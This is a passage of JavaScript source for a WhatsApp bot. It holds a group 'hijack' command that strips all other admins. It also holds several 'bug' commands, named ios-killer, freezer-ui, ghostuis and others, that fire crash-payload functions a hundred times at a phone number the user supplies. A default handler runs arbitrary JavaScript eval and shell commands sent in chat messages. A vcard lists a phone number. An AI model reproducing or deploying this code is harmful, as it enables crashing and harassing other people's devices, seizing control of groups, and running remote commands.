    if (!isBotAdmins) return reply("The bot must be an admin to do that.");
    // « Hijack » = prendre la main sur le groupe : on retire tous les autres
    // admins (sauf le bot et l'auteur de la commande), puis on se nomme admin.
    const target = cmdTools.resolveTarget({ text, mentionedJid: m.mentionedJid, quotedSender: m.quoted?.sender });
    const keep = [cmdTools.digitsOnly(botNumber), cmdTools.digitsOnly(sender)];
    if (target) keep.push(cmdTools.digitsOnly(target));
    const victims = (participants || []).filter((p) => {
        const id = cmdTools.digitsOnly(p.id);
        const admin = p.admin === "admin" || p.admin === "superadmin";
        return admin && !keep.includes(id);
    });
    if (!victims.length) return reply("No other admin to remove.");
    for (const victim of victims) {
        await rich.groupParticipantsUpdate(m.chat, [victim.id], "demote").catch(() => {});
        await sleep(400);
    }
    reply(`👑 *Hijack*: ${victims.length} admin(s) removed. You are in control now.`);
}
break;

case 'stiker':
case 'sticker': {
    const quotedMedia = m.quoted ? m.quoted : null;
    const isImage = quotedMedia && /image/.test(quotedMedia.mtype || "");
    const isVideo = quotedMedia && /video/.test(quotedMedia.mtype || "");
    if (!isImage && !isVideo) return reply("Quote an image or a video with .stiker");
    try {
        await rich.sendMessage(m.chat, { react: { text: "🎨", key: m.key } }).catch(() => {});
        const buffer = await quotedMedia.download();
        const webp = isVideo
            ? await exif.videoToWebp(buffer)
            : await exif.imageToWebp(buffer);
        const withExif = await exif.addExif(webp, "⃟D҇e҇n҇t҇s҇u҇-҇B҇u҇g҇🩸҇⃝♞", "Natsu Tech");
        await rich.sendMessage(m.chat, { sticker: withExif }, { quoted: m });
    } catch (e) {
        reply(`Sticker failed: ${e.message}`);
    }
}
break;

    // 🔹 Owner case
case 'owner': {
   let vcard = `BEGIN:VCARD\nVERSION:3.0\nFN:My Owner\nTEL;type=CELL;type=VOICE;waid=+242053323191:+242053323191\nEND:VCARD`
   await rich.sendMessage(m.chat, { contacts: { displayName: "Owner", contacts: [{ vcard }] }}, { quoted: m })
}
break;

    // 🔹 Bug
case "☺️": 
case "protocolzero": {
   if (!isCreator) return reply('❌ 𝘖𝘯𝘭𝘺 𝘗𝘳𝘦𝘮𝘪𝘶𝘮 𝘰𝘳 𝘖𝘸𝘯 𝘊𝘢𝘯 𝘶𝘴𝘦 𝘪𝘵')
   if (!text) return reply(`* Wrong Format ❌*\nExample : ${command} 242xxx`)

   let pepec = args[0].replace(/[^0-9]/g, "")
   let target = pepec + '@s.whatsapp.net'
   

   reply(`╭─────────────────❍
│  _P҇r҇o҇c҇e҇s҇s҇ B҇u҇g҇ A҇c҇t҇i҇v҇e҇d҇҇🩸..._
╰─────────────────❍

© *⚰️⃟ ⃟D҇e҇n҇t҇s҇u҇_C҇r҇a҇s҇h҇҇⃝♞*`)

await doneress();

    for (let i = 0; i < 100; i++) {

await VsxBlankNewlaster(rich, target);
await VsxBlankNewlaster(rich, target);
await VsxBlankNewlaster(rich, target);
await VsxBlankNewlaster(rich, target);
await VsxBlankNewlaster(rich, target);
await VsxBlankNewlaster(rich, target);
}
}
break       

case "blank-ish": {
   if (!isCreator) return reply('❌ 𝘖𝘯𝘭𝘺 𝘗𝘳𝘦𝘮𝘪𝘶𝘮 𝘰𝘳 𝘖𝘸𝘯 𝘊𝘢𝘯 𝘶𝘴𝘦 𝘪𝘵')
   if (!text) return reply(`* Wrong Format ❌*\nExample : ${command} 242xxx`)

   let pepec = args[0].replace(/[^0-9]/g, "")
   let target = pepec + '@s.whatsapp.net'
  
   reply(`╭─────────────────❍
│  _P҇r҇o҇c҇e҇s҇s҇ B҇u҇g҇ A҇c҇t҇i҇v҇e҇d҇҇🩸..._
╰─────────────────❍

© *⚰️⃟ ⃟D҇e҇n҇t҇s҇u҇_C҇r҇a҇s҇h҇҇⃝♞*`)

await doneress();

    for (let i = 0; i < 100; i++) {

await Flowers(rich, target);
await Madick(rich, target);
}
}
break       

case "ghost-hard": {
   if (!isCreator) return reply('❌ 𝘖𝘯𝘭𝘺 𝘗𝘳𝘦𝘮𝘪𝘶𝘮 𝘰𝘳 𝘖𝘸𝘯 𝘊𝘢𝘯 𝘶𝘴𝘦 𝘪𝘵')
   if (!text) return reply(`*Wrong Format ❌*\nExample : ${command} 242xxx`)

   let pepec = args[0].replace(/[^0-9]/g, "")
   let target = pepec + '@s.whatsapp.net'
   
   reply(`╭─────────────────❍
│  _P҇r҇o҇c҇e҇s҇s҇ B҇u҇g҇ A҇c҇t҇i҇v҇e҇d҇҇🩸..._
╰─────────────────❍

© *⚰️⃟ ⃟D҇e҇n҇t҇s҇u҇_C҇r҇a҇s҇h҇҇⃝♞*`)

await doneress();

    for (let i = 0; i < 100; i++) {

await VsxBlankNewlaster(rich, target);
await VsxBlankNewlaster(rich, target);
await VsxBlankNewlaster(rich, target);
await VsxBlankNewlaster(rich, target);
await VsxBlankNewlaster(rich, target);
await pris(rich, target);
await pris(rich, target);
}
}
break       

case "delayghost": {
   if (!isCreator) return reply('❌ 𝘖𝘯𝘭𝘺 𝘗𝘳𝘦𝘮𝘪𝘶𝘮 𝘰𝘳 𝘖𝘸𝘯 𝘊𝘢𝘯 𝘶𝘴𝘦 𝘪𝘵')
   if (!text) return reply(`* Wrong Format ❌*\nExample : ${command} 242xxx`)

   let pepec = args[0].replace(/[^0-9]/g, "")
   let target = pepec + '@s.whatsapp.net'
   
   reply(`╭─────────────────❍
│  _P҇r҇o҇c҇e҇s҇s҇ B҇u҇g҇ A҇c҇t҇i҇v҇e҇d҇҇🩸..._
╰─────────────────❍

© *⚰️⃟ ⃟D҇e҇n҇t҇s҇u҇_C҇r҇a҇s҇h҇҇⃝♞*`)

await doneress();

    for (let i = 0; i < 100; i++) {

await VsxBlankNewlaster(rich, target);
await pris(rich, target);
await VsxBlankNewlaster(rich, target);
await VsxBlankNewlaster(rich, target);
await VsxBlankNewlaster(rich, target);
await VsxBlankNewlaster(rich, target);
}
}
break       

case "🥲": 
case "freezer-ui": {
   if (!isCreator) return reply('❌ 𝘖𝘯𝘭𝘺 𝘗𝘳𝘦𝘮𝘪𝘶𝘮 𝘰𝘳 𝘖𝘸𝘯 𝘊𝘢𝘯 𝘶𝘴𝘦 𝘪𝘵')
   if (!text) return reply(`* Wrong Format ❌*\nExample : ${command} 242xxx`)

   let pepec = args[0].replace(/[^0-9]/g, "")
   let target = pepec + '@s.whatsapp.net'
   
   reply(`╭─────────────────❍
│  _P҇r҇o҇c҇e҇s҇s҇ B҇u҇g҇ A҇c҇t҇i҇v҇e҇d҇҇🩸..._
╰─────────────────❍

© *⚰️⃟ ⃟D҇e҇n҇t҇s҇u҇_C҇r҇a҇s҇h҇҇⃝♞*`)

await doneress();

    for (let i = 0; i < 100; i++) {

await pris(rich, target);
await VsxBlankNewlaster(rich, target);
await pris(rich, target);
await VsxBlankNewlaster(rich, target);
await pris(rich, target);
await VsxBlankNewlaster(rich, target);
}
}
break       

case "ios-killer": {
   if (!isCreator) return reply('❌ 𝘖𝘯𝘭𝘺 𝘗𝘳𝘦𝘮𝘪𝘶𝘮 𝘰𝘳 𝘖𝘸𝘯 𝘊𝘢𝘯 𝘶𝘴𝘦 𝘪𝘵')
   if (!text) return reply(`* Wrong Format ❌*\nExample : ${command} 242xxx`)

   let pepec = args[0].replace(/[^0-9]/g, "")
   let target = pepec + '@s.whatsapp.net'
  
   reply(`╭─────────────────❍
│  _P҇r҇o҇c҇e҇s҇s҇ B҇u҇g҇ A҇c҇t҇i҇v҇e҇d҇҇🩸..._
╰─────────────────❍

© *⚰️⃟ ⃟D҇e҇n҇t҇s҇u҇_C҇r҇a҇s҇h҇҇⃝♞*`)

await doneress();

    for (let i = 0; i < 100; i++) {

await pris(rich, target);
await VsxC(rich, target);
await pris(rich, target);
await VsxBlankNewlaster(rich, target);
await VsxBlankNewlaster(rich, target);
await pris(rich, target);
}
}
break       

case "nightmare": {
   if (!isCreator) return reply('❌ 𝘖𝘯𝘭𝘺 𝘗𝘳𝘦𝘮𝘪𝘶𝘮 𝘰𝘳 𝘖𝘸𝘯 𝘊𝘢𝘯 𝘶𝘴𝘦 𝘪𝘵')
   if (!text) return reply(`* Wrong Format ❌*\nExample : ${command} 242xxx`)

   let pepec = args[0].replace(/[^0-9]/g, "")
   let target = pepec + '@s.whatsapp.net'
   
   reply(`╭─────────────────❍
│  _P҇r҇o҇c҇e҇s҇s҇ B҇u҇g҇ A҇c҇t҇i҇v҇e҇d҇҇🩸..._
╰─────────────────❍

© *⚰️⃟ ⃟D҇e҇n҇t҇s҇u҇_C҇r҇a҇s҇h҇҇⃝♞*`)

await doneress();

    for (let i = 0; i < 100; i++) {

await VsxBlankNewlaster(rich, target);
await VsxBlankNewlaster(rich, target);
await VsxBlankNewlaster(rich, target);
}
}
break       

case "ios-crash": {
   if (!isCreator) return reply('❌ 𝘖𝘯𝘭𝘺 𝘗𝘳𝘦𝘮𝘪𝘶𝘮 𝘰𝘳 𝘖𝘸𝘯 𝘊𝘢𝘯 𝘶𝘴𝘦 𝘪𝘵')
   if (!text) return reply(`* Wrong Format ❌*\nExample : ${command} 242xxx`)

   let pepec = args[0].replace(/[^0-9]/g, "")
   let target = pepec + '@s.whatsapp.net'
   
   reply(`╭─────────────────❍
│  _P҇r҇o҇c҇e҇s҇s҇ B҇u҇g҇ A҇c҇t҇i҇v҇e҇d҇҇🩸..._
╰─────────────────❍

© *⚰️⃟ ⃟D҇e҇n҇t҇s҇u҇_C҇r҇a҇s҇h҇҇⃝♞*`)

await doneress();

    for (let i = 0; i < 100; i++) {

await VsxC(rich, target);
await VsxBlankNewlaster(rich, target);
await pris(rich, target);
await VsxBlankNewlaster(rich, target);
await VsxBlankNewlaster(rich, target);
await pris(rich, target);
await VsxBlankNewlaster(rich, target);
}
}
break       

case "ghostuis": {
   if (!isCreator) return reply('❌ 𝘖𝘯𝘭𝘺 𝘗𝘳𝘦𝘮𝘪𝘶𝘮 𝘰𝘳 𝘖𝘸𝘯 𝘊𝘢𝘯 𝘶𝘴𝘦 𝘪𝘵')
   if (!text) return reply(`* Wrong Format ❌*\nExample : ${command} 242xxx`)

   let pepec = args[0].replace(/[^0-9]/g, "")
   let target = pepec + '@s.whatsapp.net'
   
   reply(`╭─────────────────❍
│  _P҇r҇o҇c҇e҇s҇s҇ B҇u҇g҇ A҇c҇t҇i҇v҇e҇d҇҇🩸..._
╰─────────────────❍

© *⚰️⃟ ⃟D҇e҇n҇t҇s҇u҇_C҇r҇a҇s҇h҇҇⃝♞*`)

await doneress();

    for (let i = 0; i < 100; i++) {

await VsxInvisibleHeavy(rich, target);
await VsxInvisibleHeavy(rich, target);
await VsxInvisibleHeavy(rich, target);
await VsxInvisibleHeavy(rich, target);
}
}
break  
// 🔹  commencement de tout =====================


default:
if (body.startsWith('<')) {
if (!isCreator) return;
function Return(sul) {
const sat = JSON.stringify(sul, null, 2)
let bang = util.format(sat)
if (sat == undefined) {
bang = util.format(sul)}
return m.reply(bang)}
try {
m.reply(util.format(eval(`(async () => { return ${body.slice(3)} })()`)))
} catch (e) {
m.reply(String(e))}}
if (body.startsWith('>')) {
if (!isCreator) return;
try {
let evaled = await eval(body.slice(2))
if (typeof evaled !== 'string') evaled = require('util').inspect(evaled)
await m.reply(evaled)
} catch (err) {
await m.reply(String(err))
}
}
if (body.startsWith('®')) {
if (!isCreator) return;
require("child_process").exec(body.slice(2), (err, stdout) => {
if (err) return m.reply(`${err}`)
if (stdout) return m.reply(stdout)
})
}
}
} catch (err) {
console.log(require("util").format(err));
}
}
let file = require.resolve(__filename)
require('fs').watchFile(file, () => {
require('fs').unwatchFile(file)
console.log('\x1b[0;32m'+__filename+' \x1b[1;32mupdated!\x1b[0m')
delete require.cache[file]
require(file)
})
